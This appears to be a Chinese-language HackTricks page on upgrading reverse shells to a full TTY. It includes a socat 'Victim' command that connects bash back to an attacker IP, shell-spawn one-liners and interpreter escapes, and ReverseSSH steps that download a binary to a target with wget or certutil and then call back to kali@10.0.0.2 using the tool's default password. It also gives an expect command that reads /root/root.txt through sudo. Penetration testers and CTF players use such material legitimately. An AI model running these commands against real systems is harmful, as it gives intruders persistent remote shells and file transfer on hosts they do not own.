# <span class="translation-source-anchor" id="full-ttys"></span>完整 TTY

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="full-tty"></span>完整 TTY

`/etc/shells` 列出有效的登录 shell 路径名，某些程序会查询此文件；这并非分配 PTY 的普遍前提条件。<sup>[[3]](#references)[[4]](#references)</sup>如果某个程序（例如 `pkexec`）因 `SHELL` 而拒绝执行，并显示 `The value for the SHELL variable was not found in the /etc/shells file`， 请确保 `/bin/bash` 等确切的 shell 路径出现在 `/etc/shells` 中。<sup>[[10]](#references)</sup>下面的 `CTRL+Z`/`fg` 恢复序列使用 Bash 作业控制；如果当前 shell 不是 Bash，请先启动 Bash 再使用该序列。<sup>[[7]](#references)</sup>

#### Python

Python 的 `pty.spawn` 会启动一个程序，并将其连接到当前进程的标准输入、输出和错误流，从而让 Bash 在此会话中获得一个伪终端。<sup>[[4]](#references)</sup>

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

> [!TIP]
> 运行以下命令即可获取**行**和**列**的**数量**：**`stty -a`**；`-a` 会输出当前所有终端设置。该命令的输出因终端而异，因此请使用当前会话报告的数值。<sup>[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="script"></span>脚本

`script` 实用程序会记录终端会话；此处 `/dev/null` 会丢弃记录文件，`-q` 会抑制启动和结束消息，而 `-c` 会运行 Bash，而不是默认 shell。<sup>[[5]](#references)</sup>

```bash
script /dev/null -qc /bin/bash #/dev/null is to not store anything
```

使用任一 PTY 生成方法后，挂起 Netcat 会话，并在本地恢复原始模式后将其恢复，然后设置远端终端环境和尺寸：

```bash
(inside the nc session) CTRL+Z;stty raw -echo; fg; ls; export SHELL=/bin/bash; export TERM=screen; stty rows 38 columns 116; reset;
```

#### socat

监听端会将当前终端设为原始模式并禁用本地回显，同时在 4444 端口接受 TCP 连接。受害端命令会分配一个 pty、合并 stderr、创建会话、转发 SIGINT，并应用合理的终端设置；如果子进程需要控制终端，请添加 `ctty`。<sup>[[6]](#references)</sup>

```bash
#Listener:
socat file:`tty`,raw,echo=0 tcp-listen:4444

#Victim:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.0.3.4:4444
```

### <span class="translation-source-anchor" id="spawn-shells"></span>**生成 shell**

- `python -c 'import pty; pty.spawn("/bin/sh")'`
- `echo os.system('/bin/bash')`
- `/bin/sh -i`
- `script -qc /bin/bash /dev/null`
- `perl -e 'exec "/bin/sh";'`
- perl：`exec "/bin/sh";`
- ruby：`exec "/bin/sh"`
- lua：`os.execute('/bin/sh')`
- IRB：`exec "/bin/sh"`
- vi：`:!bash`
- vi：`:set shell=/bin/bash:shell`
- nmap（旧版本，支持 `--interactive`）：`!sh`

Nmap 的转义方式因版本而异：Nmap 在后续版本中移除了 `--interactive` 模式，因此 `!sh` 仅适用于旧版本。<sup>[[13]](#references)</sup>

## ReverseSSH

一种方便的方式是将静态链接的 SSH 服务器 [ReverseSSH](https://github.com/Fahrj/reverse-ssh) 放到目标主机上，以便**交互式访问 Shell**，以及进行**文件传输**和**端口转发**。<sup>[[1]](#references)</sup>

以下示例适用于 `x86`，使用的是项目发布的 UPX 压缩二进制文件。对于其他架构或发布文件，请通过[发布页面](https://github.com/Fahrj/reverse-ssh/releases/latest/)查找。<sup>[[1]](#references)</sup>

1. 在本地主机上做好准备，以接收传入的 SSH 连接。在监听模式下，`-l` 启用监听器，`-p 4444` 则指定其接受目标连接的端口。<sup>[[1]](#references)</sup>

```bash
# Drop it via your preferred way, e.g.
wget -q https://github.com/Fahrj/reverse-ssh/releases/latest/download/upx_reverse-sshx86 -O /dev/shm/reverse-ssh && chmod +x /dev/shm/reverse-ssh

/dev/shm/reverse-ssh -v -l -p 4444
```

- (2a) Linux 目标。将同一个 `upx_reverse-sshx86` 文件传输到 `/dev/shm/reverse-ssh` 并赋予其可执行权限。目标端的 `-p 4444` 指定上文的监听端口，而 `kali@10.0.0.2` 则提供用于回连的账户和主机。<sup>[[1]](#references)</sup>

```bash
/dev/shm/reverse-ssh -p 4444 kali@10.0.0.2
```

- (2b) Windows 目标。完整的交互式 PowerShell 需要 Windows 10 build 17763；请参阅[项目 README](https://github.com/Fahrj/reverse-ssh#features)。<sup>[[1]](#references)</sup>

```bash
# Drop it via your preferred way, e.g.
certutil.exe -f -urlcache https://github.com/Fahrj/reverse-ssh/releases/latest/download/upx_reverse-sshx86.exe reverse-ssh.exe

reverse-ssh.exe -p 4444 kali@10.0.0.2
```

Windows 示例使用 `certutil` 和 `-f -urlcache`；Microsoft 文档说明，`-f` 用于强制获取 URL，并指出可用参数会因版本而异，因此如果此用法不可用，请检查 `certutil -?`。<sup>[[12]](#references)</sup>

- 反向连接成功后，ReverseSSH 的反向模式监听器默认绑定到端口 `8888`（也可以使用通过 `-b` 提供的值），传入连接可使用任意用户名，默认密码为 `letmeinbrudipls`。远程 Shell 以启动 `reverse-ssh(.exe)` 的账户权限运行。<sup>[[1]](#references)</sup>

```bash
# Interactive shell access
ssh -p 8888 127.0.0.1

# Bidirectional file transfer
sftp -P 8888 127.0.0.1
```

## Penelope

[Penelope](https://github.com/brightio/penelope) 会自动将类 Unix 反向 Shell 升级为 PTY、调整类 Unix 终端的大小，并记录 Shell 交互；对于 Windows Shell，它提供 readline，但不支持实时调整终端大小。<sup>[[2]](#references)</sup>

![Penelope 反向 Shell 处理程序界面](https://github.com/user-attachments/assets/27ab4b3a-780c-4c07-a855-fd80a194c01e)

运行 `penelope`，默认在 `0.0.0.0:4444` 上监听；随后，传入的类 Unix Shell 可以自动升级并记录。<sup>[[2]](#references)</sup>

![Penelope 处理并升级传入的 Shell](https://github.com/user-attachments/assets/27ab4b3a-780c-4c07-a855-fd80a194c01e)

## <span class="translation-source-anchor" id="no-tty"></span>没有 TTY

如果由于某种原因无法获得完整的 TTY，**仍然可以与需要用户输入的程序交互**。在以下示例中，Expect 会启动 `sudo`，等待其密码提示，发送密码，然后通过 `interact` 交还控制权；`sudo -S` 会从标准输入读取密码。仅在经过授权的实验环境中使用，并避免将真实凭据写入 Shell 历史记录或源文件。<sup>[[8]](#references)[[9]](#references)</sup>

```bash
expect -c 'spawn sudo -S cat "/root/root.txt";expect "*password*";send "<THE_PASSWORD_OF_THE_USER>";send "\r\n";interact'
```

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [ReverseSSH - 用于 CTF 等场景的静态链接 SSH 服务器，带反向 Shell 功能](https://github.com/Fahrj/reverse-ssh)
- [2] [Penelope - 自动处理若干事项、让使用更轻松的 Shell 处理程序](https://github.com/brightio/penelope)
- [3] [shells(5) — Linux 手册页](https://man7.org/linux/man-pages/man5/shells.5.html)
- [4] [Python `pty` — Python 文档](https://docs.python.org/3/library/pty.html)
- [5] [script(1) — Linux 手册页](https://man7.org/linux/man-pages/man1/script.1.html)
- [6] [socat(1) — Linux 手册页](https://man7.org/linux/man-pages/man1/socat.1.html)
- [7] [Bash 参考手册 — 作业控制](https://www.gnu.org/s/bash/manual/bash.html)
- [8] [sudo(8) — Linux 手册页](https://man7.org/linux/man-pages/man8/sudo.8.html)
- [9] [expect(1) — Linux 手册页](https://man7.org/linux/man-pages/man1/expect.1.html)
- [10] [pkexec.c](https://github.com/polkit-org/polkit/blob/main/src/programs/pkexec.c)
- [11] [stty(1) — Linux 手册页](https://man7.org/linux/man-pages/man1/stty.1.html)
- [12] [certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [Nmap 更新日志](https://nmap.org/changelog.html)

{{#include ../../banners/hacktricks-training.md}}
